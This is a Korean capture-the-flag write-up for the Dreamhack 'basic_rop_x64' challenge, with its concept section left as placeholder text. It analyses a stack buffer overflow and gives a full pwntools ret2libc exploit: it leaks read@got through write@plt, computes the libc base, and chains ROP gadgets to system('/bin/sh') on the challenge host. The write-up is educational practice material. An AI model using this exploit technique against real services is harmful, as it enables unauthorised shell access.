### 🍞 개념

---

개념개념

### 🔎 코드 분석

---

```c
#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <unistd.h>

void alarm_handler() {
    puts("TIME OUT");
    exit(-1);
}

void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);

    signal(SIGALRM, alarm_handler);
    alarm(30);
}

int main(int argc, char *argv[]) {
    char buf[0x40] = {};

    initialize();

    read(0, buf, 0x400);
    write(1, buf, sizeof(buf));

    return 0;
}

```

<img width="738" height="312" alt="image" src="https://github.com/user-attachments/assets/40f39851-4bab-4890-8fc6-83eb1e7db884" />

거의 다 꺼져있지만 NX가 켜져있기 때문에 쉘코드 주입 불가능, ROP 사용해야 함

<img width="1398" height="1190" alt="image" src="https://github.com/user-attachments/assets/54fe72b3-62fc-4324-b671-7eb8fcfd0d9f" />

buf가 `rbp-0x40`에 위치한 것을 확인 가능

### 🗡️ 익스플로잇

---

#### 1️⃣ libc base 유출

`system` 함수가 코드 내에 없기 때문에 libc base를 통해 호출해야 함

```c
int main(int argc, char *argv[]) {
    char buf[0x40] = {};

    initialize();

    read(0, buf, 0x400);
    write(1, buf, sizeof(buf));

    return 0;
}
```

라이브러리에 속하는 함수 중 코드 내에서 실행되는건 `read`와 `write`

`read`를 호출하면서 `read@got`가 resolve 됐을테니 `read@got`를 leak하여 오프셋을 구하면 좋음 

`write` 도 코드 내에서 사용되기 때문에 `write@plt`를 통해 leak할 수 있다

```c
write(1, read@got, 8)
```

<img width="1364" height="1190" alt="image" src="https://github.com/user-attachments/assets/c05aad6b-e7f6-4d58-aec9-86b16144299c" />

```c
pop_rdi = 0x400883
pop_rsi = 0x400881

payload = b'A'*0x40 + b'B'*0x8
payload += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(read_got) + p64(8)
payload += p64(write_plt)
```

```c
payload += p64(main)
```

유출 후 다시 페이로드를 날려야 하기 때문에 main으로 돌아가도록 한다

```c
p.send(payload)

p.recvuntil(b'A'*0x40)
read = u64(p.recvn(6)+b'\x00'*2)
```

유출된 got 값을 받은 뒤 libc base를 계산한다

```python
libc_base = read - read_offset

system = libc_base + system_offset
binsh = libc_base + binsh
```

#### 2️⃣ ROP 가젯

유출한 system 함수의 주소를 바탕으로 system(”/bin/sh”)를 호출해야 함

```python
payload = b'A'*0x40 + b'B'*0x8
payload += p64(pop_rdi) + p64(binsh)
payload += p64(system)

p.send(payload)
```

#### 전체 코드

```python
from pwn import *

p = remote("host3.dreamhack.games", 17780)
elf = ELF("./basic_rop_x64")
libc = ELF("./libc.so.6")

read_got = elf.got["read"]
write_plt = elf.plt["write"]
main = elf.symbols["main"]

read_offset = libc.symbols["read"]
system_offset = libc.symbols["system"]
binsh = list(libc.search(b"/bin/sh"))[0]

pop_rdi = 0x400883
pop_rsi = 0x400881

payload = b'A'*0x40 + b'B'*0x8
payload += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(read_got) + p64(8)
payload += p64(write_plt)

payload += p64(main)

p.send(payload)

p.recvuntil(b'A'*0x40)
read = u64(p.recvn(6)+b'\x00'*2)

libc_base = read - read_offset

system = libc_base + system_offset
binsh = libc_base + binsh

payload = b'A'*0x40 + b'B'*0x8
payload += p64(pop_rdi) + p64(binsh)
payload += p64(system)

p.send(payload)

p.interactive()
```
